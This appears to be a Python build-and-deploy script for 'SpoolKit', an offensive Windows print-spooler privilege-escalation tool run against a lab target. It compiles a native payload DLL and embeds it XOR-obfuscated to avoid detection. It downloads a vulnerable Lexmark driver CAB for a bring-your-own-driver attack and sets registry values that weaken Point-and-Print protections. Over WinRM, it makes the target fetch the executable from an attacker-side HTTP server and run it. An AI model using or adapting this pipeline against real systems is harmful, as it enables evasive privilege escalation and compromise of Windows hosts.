#!/usr/bin/env python3
"""Build + deploy + run SpoolKit.exe on SRV1 (the test target).

Usage:
  python3 deploy.py            # compile, serve, upload, run
  python3 deploy.py --weaken   # also set the vulnerable Point-and-Print config first
  python3 deploy.py --restore  # also reset the secure Point-and-Print config first

Assumes: mono (mcs) installed; pywinrm installed; SRV1 reachable on 192.168.122.20
with Administrator over WinRM (5985); password from $SPOOLKIT_PASS.
"""
import base64
import http.server
import os
import socketserver
import subprocess
import sys
import threading

import winrm

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'SpoolKit.cs')
EXE = os.path.join(HERE, 'SpoolKit.exe')
TARGET = '192.168.122.20'
USER = 'Administrator'
PASS = os.environ.get('SPOOLKIT_PASS', '')
HTTP_PORT = 8000

WEAKEN = r'''
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 0 /f | Out-Null
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /v NoWarningNoElevationOnInstall /t REG_DWORD /d 1 /f | Out-Null
'''
RESTORE = r'''
reg delete "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /f | Out-Null
'''


def compile():
    payload_c = os.path.join(HERE, 'payload', 'payload.c')
    payload_dll = os.path.join(HERE, 'payload', 'payload.dll')
    payload_cs = os.path.join(HERE, 'Payload.cs')
    drivers_dir = os.path.join(HERE, 'drivers')
    lexmark_cab = os.path.join(drivers_dir, 'LMUD1o40.cab')
    # 1. build the native payload DLL (MinGW)
    subprocess.run(['x86_64-w64-mingw32-gcc', '-shared', '-o', payload_dll, payload_c, '-s'], check=True)
    # 2. embed it as a C# byte array, XOR-obfuscated (evasion: no plaintext DLL on disk)
    data = open(payload_dll, 'rb').read()
    key = 0x3C
    enc = bytes(b ^ key for b in data)
    lines = [','.join(str(b) for b in enc[i:i + 24]) for i in range(0, len(enc), 24)]
    with open(payload_cs, 'w') as f:
        f.write("// Auto-generated: embedded SpoolKit payload DLL (payload.dll), XOR-obfuscated.\n")
        f.write("static class Payload\n{\n    static readonly byte[] Enc = new byte[]\n    {\n")
        f.write(",\n".join('        ' + l for l in lines))
        f.write("\n    };\n")
        f.write(f"    const byte Key = 0x{key:02X};\n")
        f.write("    public static byte[] Dll\n    {\n        get\n        {\n            var r = new byte[Enc.Length];\n            for (int i = 0; i < Enc.Length; i++) r[i] = (byte)(Enc[i] ^ Key);\n            return r;\n        }\n    }\n}\n")
    # 3. fetch the Lexmark driver CAB (embedded as a resource for airgapped BYOVD)
    if not os.path.exists(lexmark_cab):
        os.makedirs(drivers_dir, exist_ok=True)
        url = 'https://github.com/jacob-baines/concealed_position/raw/main/cab_files/ACIDDAMAGE/LMUD1o40.cab'
        print(f'downloading {url} ...')
        subprocess.run(['curl', '-sL', '-o', lexmark_cab, url], check=True)
    # 4. compile the C# tool (embed the CAB as a managed resource)
    subprocess.run(['mcs', '-out:' + EXE, '-r:System.ServiceProcess.dll',
                    '-resource:' + lexmark_cab + ',LexmarkCab.cab', SRC, payload_cs, 'Drivers.cs'], check=True)
    print(f'compiled {EXE} ({os.path.getsize(EXE)} bytes, payload {len(data)} bytes, XOR key 0x{key:02X})')


def serve():
    os.chdir(HERE)
    handler = http.server.SimpleHTTPRequestHandler
    socketserver.TCPServer.allow_reuse_address = True
    httpd = socketserver.TCPServer(('0.0.0.0', HTTP_PORT), handler)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    return httpd


def winrm_session():
    return winrm.Session(f'http://{TARGET}:5985/wsman', auth=(USER, PASS), transport='ntlm')


def main():
    do_weaken = '--weaken' in sys.argv
    do_restore = '--restore' in sys.argv
    # forward every other arg to SpoolKit.exe, quoting args with spaces
    forward = [a for a in sys.argv[1:] if a not in ('--weaken', '--restore')]
    spoolkit_args = ' '.join('"' + a + '"' if ' ' in a else a for a in forward)

    compile()
    httpd = serve()
    s = winrm_session()

    if do_restore:
        s.run_ps(RESTORE)
        print('config restored (secure)')
    if do_weaken:
        s.run_ps(WEAKEN)
        print('config weakened (Restrict=0, NoWarningNoElevation=1)')

    cmd = (f"Invoke-WebRequest http://192.168.122.1:{HTTP_PORT}/SpoolKit.exe -OutFile C:\\SpoolKit.exe; "
           f"C:\\SpoolKit.exe {spoolkit_args}")
    r = s.run_ps(cmd)
    print(r.std_out.decode(errors='replace'))
    err = r.std_err.decode(errors='replace')
    if err.strip():
        print('--- stderr (tail) ---')
        print(err[-500:])

    httpd.shutdown()


if __name__ == '__main__':
    main()
